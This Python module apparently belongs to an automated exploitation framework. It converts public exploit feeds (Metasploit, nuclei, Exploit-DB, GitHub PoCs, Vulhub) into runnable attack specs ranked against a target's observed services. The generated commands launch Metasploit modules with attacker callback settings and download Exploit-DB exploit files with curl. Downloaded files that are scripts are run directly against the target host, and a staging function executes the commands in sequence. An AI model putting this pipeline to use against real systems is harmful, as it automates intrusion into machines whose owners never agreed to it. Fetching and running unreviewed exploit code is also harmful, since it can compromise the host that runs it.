"""Exploit stock built from the synced public vulnerability feeds.

One contract: every exploit-bearing feed row becomes an
:class:`~modules.atomic_exploit.parser.ExploitSpec` with a stable
``feed_`` id, so the same rows flow into the surfaces that already own
exploit dispatch:

- ``auto_pwn`` ranking/execution (the atomic catalogue merge),
- ``apt_chain`` steps (``atomic_exploit run --id <id>``),
- ``auto_loop`` selection (:class:`modules.selection.feed.FeedSelector`).

Sources keep their native strength: Metasploit and nuclei rows are
runnable (a deterministic runner exists), Exploit-DB rows stage the public
exploit and run it when the file type is executable, PoC-in-GitHub and
Vulhub rows are review stock (``probe_only``) because running an untrusted
repository or spinning a lab is an operator decision.

Specs are built lazily from the artefacts (never materialized as YAML
files) and cached against their file stamps, so a sync invalidates them
automatically. Matching is prefiltered by the observed services: a target
never walks the whole 200k-row stock.
"""

from __future__ import annotations

import hashlib
import logging
import re
import shlex
import threading
from collections.abc import Iterator, Mapping, Sequence
from typing import Any

from core.cve_ids import normalize_cve
from modules.atomic_exploit.parser import ExploitCommand, ExploitSpec
from modules.lazy_feeds import store

log = logging.getLogger("lazy_feeds.stock")

STOCK_SOURCES: dict[str, float] = {
    "metasploit": 0.85,
    "nuclei": 0.70,
    "exploitdb": 0.55,
    "pocgithub": 0.45,
    "vulhub": 0.40,
}

MAX_SPECS_PER_TARGET = 400
MAX_ROWS_PER_SOURCE = 150_000
MAX_HINTS = 4

RUNNABLE_EXTENSIONS = frozenset({"py", "pl", "rb", "php", "sh"})
INTERPRETER_BY_EXT = {"py": "python3", "pl": "perl", "rb": "ruby", "php": "php", "sh": "bash"}

_PATH_SEGMENT_NOISE = frozenset(
    {
        "exploit",
        "auxiliary",
        "post",
        "payload",
        "encoder",
        "nop",
        "evasion",
        "gather",
        "scanner",
        "admin",
        "server",
        "client",
        "http",
        "tcp",
        "udp",
        "misc",
        "multi",
        "linux",
        "windows",
        "unix",
        "osx",
        "macos",
        "apple_ios",
        "android",
        "solaris",
        "aix",
        "hpux",
        "bsd",
        "generic",
        "local",
        "remote",
    }
)

_TOKEN_RE = re.compile(r"[a-z0-9][a-z0-9_.-]{2,}")
_MSF_NAME_RE = re.compile(r"^[a-z0-9_/.-]+$")

_STAGE_DIR = "sessions/feeds/staged"

_LOCK = threading.Lock()
_ROW_CACHE: dict[str, Any] = {"stamp": None, "rows": None}
_INDEX_CACHE: dict[str, Any] = {"stamp": None, "index": None}
_RESOLVED: dict[str, ExploitSpec] = {}


def _artefact_stamp() -> tuple:
    """Return a change-detection stamp over the stock artefacts."""
    stamp = []
    for source in STOCK_SOURCES:
        path = store.artifact_path(source)
        try:
            stat = path.stat()
            stamp.append((source, int(stat.st_mtime), int(stat.st_size)))
        except OSError:
            stamp.append((source, 0, 0))
    return tuple(stamp)


def _intel_stamp() -> tuple:
    """Return a change-detection stamp over the product-index artefacts."""
    stamp = []
    for source in ("kev", "nvd"):
        path = store.artifact_path(source)
        try:
            stat = path.stat()
            stamp.append((source, int(stat.st_mtime), int(stat.st_size)))
        except OSError:
            stamp.append((source, 0, 0))
    return tuple(stamp)


def _stock_rows() -> list[tuple[str, dict[str, Any]]]:
    """Return ``(source, row)`` pairs from every stock artefact (cached)."""
    stamp = _artefact_stamp()
    with _LOCK:
        if _ROW_CACHE["stamp"] == stamp and _ROW_CACHE["rows"] is not None:
            return _ROW_CACHE["rows"]
        rows: list[tuple[str, dict[str, Any]]] = []
        for source in STOCK_SOURCES:
            for row in store.load_rows(source)[:MAX_ROWS_PER_SOURCE]:
                rows.append((source, row))
        _ROW_CACHE.update({"stamp": stamp, "rows": rows})
        _RESOLVED.clear()
        return rows


def _tokens(text: str) -> list[str]:
    """Split text into lower-case product-ish tokens."""
    return _TOKEN_RE.findall(str(text or "").lower())


def _service_tokens(token: str) -> list[str]:
    """Expand one token through the canonical service alias table."""
    try:
        from modules.service_aliases import CANONICAL_SERVICE_ALIASES

        for canonical, aliases in CANONICAL_SERVICE_ALIASES.items():
            if token == canonical or token in aliases:
                return [canonical, *aliases]
    except Exception:
        pass
    return [token]


def _product_index() -> dict[str, list[str]]:
    """Return ``CVE -> product tokens`` fused from KEV and NVD (cached)."""
    stamp = _intel_stamp()
    with _LOCK:
        if _INDEX_CACHE["stamp"] == stamp and _INDEX_CACHE["index"] is not None:
            return _INDEX_CACHE["index"]
        index: dict[str, list[str]] = {}
        for row in store.load_rows("kev"):
            cve = normalize_cve(str(row.get("cve", "")))
            values = [row.get("product", ""), row.get("vendor", "")]
            if cve:
                bucket = index.setdefault(cve, [])
                for token in _tokens(" ".join(str(value) for value in values)):
                    if token not in bucket and len(bucket) < MAX_HINTS:
                        bucket.append(token)
        for row in store.load_rows("nvd"):
            cve = normalize_cve(str(row.get("cve", "")))
            if not cve:
                continue
            bucket = index.setdefault(cve, [])
            for product in row.get("products") or []:
                for token in _tokens(str(product.get("product", ""))):
                    if token not in bucket and len(bucket) < MAX_HINTS:
                        bucket.append(token)
        _INDEX_CACHE.update({"stamp": stamp, "index": index})
        return index


def _hints(
    source: str,
    row: Mapping[str, Any],
    index: Mapping[str, list[str]],
) -> tuple[list[str], list[str], int]:
    """Derive ``(products, services, port)`` for one stock row.

    Args:
        source: Stock source name.
        row: Normalized feed row.
        index: CVE -> product tokens fused index.

    Returns:
        Product hints, service hints and a declared target port (0 = none).
    """
    cve = normalize_cve(str(row.get("cve", "")))
    products: list[str] = list(index.get(cve, [])) if cve else []
    services: list[str] = []
    port = 0

    def add_product(token: str) -> None:
        token = str(token or "").strip().lower()
        if token and token not in products and len(products) < MAX_HINTS:
            products.append(token)

    def add_service(token: str) -> None:
        for item in _service_tokens(str(token or "").strip().lower()):
            if item and item not in services and len(services) < MAX_HINTS:
                services.append(item)

    if source == "metasploit":
        for segment in str(row.get("path", "")).split("/"):
            token = segment.strip().lower()
            if token and token not in _PATH_SEGMENT_NOISE:
                add_product(token)
        platform = str(row.get("platform", "")).strip().lower()
        if platform in ("linux", "windows"):
            add_product(platform)
        port = int(row.get("rport") or 0)
    elif source == "nuclei":
        path = str(row.get("path", ""))
        add_service(path.split("/")[0] if "/" in path else "")
        port = 80 if str(row.get("path", "")).startswith("http/") else 0
    elif source == "exploitdb":
        port = int(row.get("port") or 0)
        add_product(str(row.get("platform", "")))
        for token in _tokens(f"{row.get('title', '')} {row.get('tags', '')}"):
            add_product(token)
    elif source == "pocgithub":
        for token in _tokens(str(row.get("repo", ""))):
            if "cve" in token:
                continue
            add_product(token)
    elif source == "vulhub":
        add_product(str(row.get("app", "")))
        add_service(str(row.get("app", "")))

    products = [token for token in products if len(token) >= 3]
    return products, services, port


def _spec_id(source: str, key: str) -> str:
    """Return the stable catalogue id for one feed row.

    Args:
        source: Stock source name.
        key: Row identity (module name, EDB id, repo, ...).

    Returns:
        ``feed_<source>_<slug>_<hash>`` bounded to the 64-char id limit.
    """
    prefix = f"feed_{source}_"
    digest = hashlib.sha256(str(key).encode("utf-8", "replace")).hexdigest()[:8]
    slug = re.sub(r"[^a-z0-9]+", "_", str(key).lower()).strip("_")
    room = 63 - len(prefix) - len(digest) - 1
    slug = (slug[:room] or "item").strip("_") or "item"
    return f"{prefix}{slug}_{digest}"


def _severity(cvss: float, label: str = "") -> str:
    """Classify severity from a CVSS score or a label."""
    text = str(label or "").strip().lower()
    if text in ("critical", "high", "medium", "low"):
        return text
    if cvss >= 9.0:
        return "critical"
    if cvss >= 7.0:
        return "high"
    if cvss >= 4.0:
        return "medium"
    return "low"


def _metasploit_spec(row: Mapping[str, Any], spec_id: str, products, services, port) -> ExploitSpec | None:
    """Build a runnable Metasploit spec.

    The module's default remote port rides ``exec_shell_port`` purely as an
    open-port matcher (``has_exec`` stays False without a trigger), so a
    module for port 445 ranks against a host exposing SMB.
    """
    fullname = str(row.get("fullname", "")).strip()
    if not fullname or not _MSF_NAME_RE.match(fullname):
        return None
    rank = int(row.get("rank") or 0)
    severity = "high" if rank >= 5 else "medium" if rank >= 3 else "low"
    rport = f"set RPORT {port}; " if port else ""
    command = (
        f'msfconsole -q -x "use {fullname}; set RHOSTS {{rhost}}; {rport}'
        'set LHOST {lhost}; set LPORT {lport}; run; exit -y"'
    )
    return ExploitSpec(
        id=spec_id,
        mitre_id="",
        cve=normalize_cve(str(row.get("cve", ""))),
        title=str(row.get("title", "") or fullname),
        severity=severity,
        confidence=min(0.95, 0.80 + rank * 0.02),
        platforms=[str(row.get("platform", "")).lower()] if row.get("platform") else [],
        services=services,
        products=products,
        versions=[],
        requires_binaries=["msfconsole"],
        commands=[ExploitCommand(run=command, timeout=300)],
        exec_shell_port=port,
        source="feed:metasploit",
    )


def _nuclei_spec(row: Mapping[str, Any], spec_id: str, products, services, port) -> ExploitSpec | None:
    """Build a safe nuclei detection spec."""
    cve = normalize_cve(str(row.get("cve", "")))
    if not cve:
        return None
    command = f"nuclei -target {{rhost}} -id {cve} -silent -no-color"
    return ExploitSpec(
        id=spec_id,
        mitre_id="",
        cve=cve,
        title=str(row.get("name", "") or cve),
        severity=_severity(float(row.get("cvss") or 0.0), str(row.get("severity", ""))),
        confidence=0.70,
        platforms=[],
        services=services,
        products=products,
        versions=[],
        requires_binaries=["nuclei"],
        commands=[ExploitCommand(run=command, timeout=180)],
        probe_only=False,
        source="feed:nuclei",
    )


def _exploitdb_spec(row: Mapping[str, Any], spec_id: str, products, services, port) -> ExploitSpec | None:
    """Build an Exploit-DB spec: stage the public exploit, run it when typed."""
    raw_url = str(row.get("raw_url", "") or "")
    edb_id = str(row.get("edb_id", "") or "").strip()
    if not raw_url or not edb_id:
        return None
    extension = raw_url.rsplit(".", 1)[-1].lower() if "." in raw_url.rsplit("/", 1)[-1] else ""
    target = f"sessions/feeds/edb_{edb_id}.{extension or 'txt'}"
    commands = [
        ExploitCommand(
            run=f"curl -fsSL --max-time 60 {shlex.quote(raw_url)} -o {shlex.quote(target)}",
            timeout=90,
        )
    ]
    runnable = extension in RUNNABLE_EXTENSIONS
    if runnable:
        interpreter = INTERPRETER_BY_EXT[extension]
        commands.append(
            ExploitCommand(run=f"{interpreter} {shlex.quote(target)} {{rhost}} {{rport}}", timeout=120)
        )
    return ExploitSpec(
        id=spec_id,
        mitre_id="",
        cve=normalize_cve(str(row.get("cve", ""))),
        title=str(row.get("title", "") or f"Exploit-DB {edb_id}"),
        severity="high" if row.get("verified") else "medium",
        confidence=0.55 if runnable else 0.35,
        platforms=[str(row.get("platform", "")).lower()] if row.get("platform") else [],
        services=services,
        products=products,
        versions=[],
        requires_binaries=["curl", INTERPRETER_BY_EXT[extension]] if runnable else ["curl"],
        commands=commands,
        probe_only=not runnable,
        exec_shell_port=port,
        source="feed:exploitdb",
    )


def _poc_spec(row: Mapping[str, Any], spec_id: str, products, services, port) -> ExploitSpec | None:
    """Build a review-only PoC repository spec."""
    url = str(row.get("url", "") or "")
    if not url.startswith("https://github.com/"):
        return None
    command = f"git clone --depth 1 {shlex.quote(url)} {shlex.quote(f'{_STAGE_DIR}/{spec_id}')}"
    return ExploitSpec(
        id=spec_id,
        mitre_id="",
        cve=normalize_cve(str(row.get("cve", ""))),
        title=str(row.get("repo", "") or url),
        severity="medium",
        confidence=0.45,
        platforms=[],
        services=services,
        products=products,
        versions=[],
        requires_binaries=["git"],
        commands=[ExploitCommand(run=command, timeout=120)],
        probe_only=True,
        source="feed:pocgithub",
    )


def _vulhub_spec(row: Mapping[str, Any], spec_id: str, products, services, port) -> ExploitSpec | None:
    """Build a review-only lab spec pointing at the Vulhub write-up."""
    readme = str(row.get("readme_url", "") or "")
    url = str(row.get("url", "") or "")
    if readme:
        command = f"curl -fsSL --max-time 60 {shlex.quote(readme)} -o {shlex.quote(f'sessions/feeds/vulhub_{spec_id}.md')}"
    else:
        command = f"echo {shlex.quote('Vulhub lab: ' + url)}"
    return ExploitSpec(
        id=spec_id,
        mitre_id="",
        cve=normalize_cve(str(row.get("cve", ""))),
        title=f"Vulhub lab {row.get('app', '')} {row.get('cve', '')}".strip(),
        severity="medium",
        confidence=0.40,
        platforms=[],
        services=services,
        products=products,
        versions=[],
        requires_binaries=["curl"],
        commands=[ExploitCommand(run=command, timeout=90)],
        probe_only=True,
        source="feed:vulhub",
    )


_BUILDERS = {
    "metasploit": _metasploit_spec,
    "nuclei": _nuclei_spec,
    "exploitdb": _exploitdb_spec,
    "pocgithub": _poc_spec,
    "vulhub": _vulhub_spec,
}


def _row_key(source: str, row: Mapping[str, Any]) -> str:
    """Return the identity key of one stock row."""
    if source == "metasploit":
        return f"{row.get('fullname', '')}:{row.get('cve', '')}"
    if source == "nuclei":
        return str(row.get("cve", ""))
    if source == "exploitdb":
        return f"{row.get('edb_id', '')}:{row.get('cve', '')}"
    if source == "pocgithub":
        return f"{row.get('url', '')}"
    return f"{row.get('path', '')}:{row.get('cve', '')}"


def _build(source: str, row: Mapping[str, Any], index: Mapping[str, list[str]]) -> ExploitSpec | None:
    """Build the spec for one row, None when it has no usable hints."""
    products, services, port = _hints(source, row, index)
    if not products and not services and not port:
        return None
    spec_id = _spec_id(source, _row_key(source, row))
    builder = _BUILDERS.get(source)
    if builder is None:
        return None
    try:
        return builder(row, spec_id, products, services, port)
    except (TypeError, ValueError) as exc:
        log.warning("stock row skipped (%s): %s", source, exc)
        return None


def _observed(services: Sequence[Mapping[str, Any]]) -> tuple[set[str], str, set[int], set[str]]:
    """Return ``(service tokens, product text, ports, cves)`` for a target."""
    service_tokens: set[str] = set()
    product_text: list[str] = []
    ports: set[int] = set()
    cves: set[str] = set()
    for svc in services or []:
        name = str(svc.get("name", "") or svc.get("service", "")).strip().lower()
        if name:
            service_tokens.update(_service_tokens(name))
        product_text.append(f"{svc.get('product', '')} {svc.get('version', '')}".lower())
        try:
            ports.add(int(str(svc.get("port", "") or 0)))
        except (TypeError, ValueError):
            continue
    joined = " ".join(product_text)
    for cve in re.findall(r"CVE-\d{4}-\d{4,7}", joined, re.IGNORECASE):
        cves.add(cve.upper())
    return service_tokens, joined, ports, cves


def _row_relevant(
    source: str,
    row: Mapping[str, Any],
    index: Mapping[str, list[str]],
    service_tokens: set[str],
    product_text: str,
    ports: set[int],
    cves: set[str],
) -> bool:
    """Cheaply decide whether one row can match the observed target.

    Args:
        source: Stock source.
        row: Feed row.
        index: CVE -> product tokens.
        service_tokens: Expanded observed service tokens.
        product_text: Concatenated observed product/version text.
        ports: Observed open ports.
        cves: CVEs already present in the world model.

    Returns:
        True when the row is worth building into a spec.
    """
    cve = normalize_cve(str(row.get("cve", "")))
    if cve and cve in cves:
        return True
    if cve and any(token in product_text for token in index.get(cve, [])):
        return True
    if source == "metasploit":
        segments = [segment for segment in str(row.get("path", "")).split("/") if segment]
        hinted: set[str] = set()
        for segment in segments:
            hinted.update(_service_tokens(segment.lower()))
        try:
            if int(row.get("rport") or 0) in ports:
                return True
        except (TypeError, ValueError):
            pass
        return bool(hinted & service_tokens)
    if source == "nuclei":
        head = str(row.get("path", "")).split("/")[0].lower()
        return bool(set(_service_tokens(head)) & service_tokens)
    if source == "exploitdb":
        try:
            if int(row.get("port") or 0) in ports:
                return True
        except (TypeError, ValueError):
            pass
        return any(token in product_text for token in _tokens(str(row.get("title", ""))))
    if source == "vulhub":
        app = str(row.get("app", "")).lower()
        return app in product_text or bool(set(_service_tokens(app)) & service_tokens)
    return False


def _specs_for(
    services: Sequence[Mapping[str, Any]] | None,
    limit: int,
) -> Iterator[ExploitSpec]:
    """Yield specs, prefiltered by the observed target when provided."""
    index = _product_index()
    rows = _stock_rows()
    if services is None:
        for source, row in rows:
            spec = _build(source, row, index)
            if spec is not None:
                yield spec
        return
    service_tokens, product_text, ports, cves = _observed(services)
    count = 0
    for source, row in rows:
        if count >= limit:
            return
        if not _row_relevant(source, row, index, service_tokens, product_text, ports, cves):
            continue
        spec = _build(source, row, index)
        if spec is None:
            continue
        count += 1
        yield spec


def stock_specs(
    services: Sequence[Mapping[str, Any]] | None = None,
    limit: int = MAX_SPECS_PER_TARGET,
) -> dict[str, ExploitSpec]:
    """Return stock specs keyed by id.

    Args:
        services: Observed service rows (``name``/``product``/``version``/
            ``port``); when provided the stock is prefiltered to relevant
            rows so a target never walks the whole catalogue.
        limit: Maximum specs returned for a filtered target.

    Returns:
        Ordered id -> spec mapping.
    """
    out: dict[str, ExploitSpec] = {}
    for spec in _specs_for(services, limit):
        out.setdefault(spec.id, spec)
    return out


def merged_specs(
    base: Mapping[str, ExploitSpec],
    services: Sequence[Mapping[str, Any]] | None = None,
    limit: int = MAX_SPECS_PER_TARGET,
) -> dict[str, ExploitSpec]:
    """Merge stock specs into an existing catalogue without overwriting it.

    Args:
        base: Curated YAML catalogue.
        services: Observed services for prefiltering.
        limit: Stock spec cap.

    Returns:
        A new mapping with the curated entries winning on id collisions.
    """
    merged = dict(base)
    try:
        for spec_id, spec in stock_specs(services, limit=limit).items():
            merged.setdefault(spec_id, spec)
    except Exception as exc:
        log.warning("feed stock unavailable: %s", exc)
    return merged


def resolve_spec(spec_id: str) -> ExploitSpec | None:
    """Return one stock spec by id, or None.

    Args:
        spec_id: ``feed_...`` identifier.

    Returns:
        The spec when the synced artefacts still produce it.
    """
    token = str(spec_id or "").strip()
    if not token.startswith("feed_"):
        return None
    with _LOCK:
        cached = _RESOLVED.get(token)
    if cached is not None:
        return cached
    for spec in _specs_for(None, limit=0):
        if spec.id == token:
            with _LOCK:
                _RESOLVED[token] = spec
            return spec
    return None


def stock_ids_for_cve(cve: str) -> list[str]:
    """Return every stock spec id bound to one CVE.

    Args:
        cve: CVE identifier.

    Returns:
        Stable spec ids in source order; empty when nothing matches.
    """
    wanted = normalize_cve(cve)
    if not wanted:
        return []
    index = _product_index()
    out: list[str] = []
    for source, row in _stock_rows():
        if normalize_cve(str(row.get("cve", ""))) != wanted:
            continue
        spec = _build(source, row, index)
        if spec is not None and spec.id not in out:
            out.append(spec.id)
    return out


def stock_rows(
    *,
    service: str = "",
    cve: str = "",
    source: str = "",
    limit: int = 50,
) -> list[dict[str, Any]]:
    """Return stock summaries for operator display.

    Args:
        service: Restrict to rows hinting at this service token.
        cve: Restrict to one CVE id.
        source: Restrict to one stock source.
        limit: Maximum rows.

    Returns:
        Summary rows ``{id, source, cve, title, confidence, runnable,
        products, services, url}``.
    """
    wanted_cve = normalize_cve(cve) if cve else ""
    wanted_service = str(service or "").strip().lower()
    out: list[dict[str, Any]] = []
    index = _product_index()
    for origin, row in _stock_rows():
        if source and origin != source:
            continue
        row_cve = normalize_cve(str(row.get("cve", "")))
        if wanted_cve and row_cve != wanted_cve:
            continue
        spec = _build(origin, row, index)
        if spec is None:
            continue
        if wanted_service and wanted_service not in spec.services and not any(
            wanted_service in product for product in spec.products
        ):
            continue
        out.append(
            {
                "id": spec.id,
                "source": origin,
                "cve": spec.cve,
                "title": spec.title,
                "confidence": round(spec.confidence, 2),
                "runnable": not spec.probe_only,
                "products": list(spec.products),
                "services": list(spec.services),
                "url": str(row.get("url", "") or ""),
            }
        )
        if len(out) >= max(1, limit):
            break
    out.sort(key=lambda item: (not item["runnable"], -item["confidence"]))
    return out


def stage(spec_id: str, *, run: bool = False) -> dict[str, Any]:
    """Stage one stock item: show its commands, optionally run them.

    Args:
        spec_id: Stock id.
        run: Execute the commands in order through the safe shell.

    Returns:
        ``{ok, id, title, commands, executed, output}`.
    """
    spec = resolve_spec(spec_id)
    if spec is None:
        return {"ok": False, "id": spec_id, "error": "unknown stock id (sync the feeds first?)"}
    commands = [step.run for step in spec.commands]
    result: dict[str, Any] = {
        "ok": True,
        "id": spec.id,
        "title": spec.title,
        "cve": spec.cve,
        "commands": commands,
        "executed": False,
        "output": "",
    }
    if not run:
        return result
    from core.safe_exec import safe_run_shell

    chunks: list[str] = []
    for step in spec.commands:
        try:
            proc = safe_run_shell(
                step.run,
                allow=True,
                reason="feed stock staging (operator requested)",
                timeout=step.timeout,
            )
            chunks.append((proc.stdout or "") + (proc.stderr or ""))
        except Exception as exc:
            result["ok"] = False
            chunks.append(f"[error] {step.run}: {exc}")
            break
    result["executed"] = True
    result["output"] = "\n".join(chunks).strip()
    return result


__all__ = [
    "MAX_SPECS_PER_TARGET",
    "RUNNABLE_EXTENSIONS",
    "STOCK_SOURCES",
    "merged_specs",
    "resolve_spec",
    "stage",
    "stock_ids_for_cve",
    "stock_rows",
    "stock_specs",
]
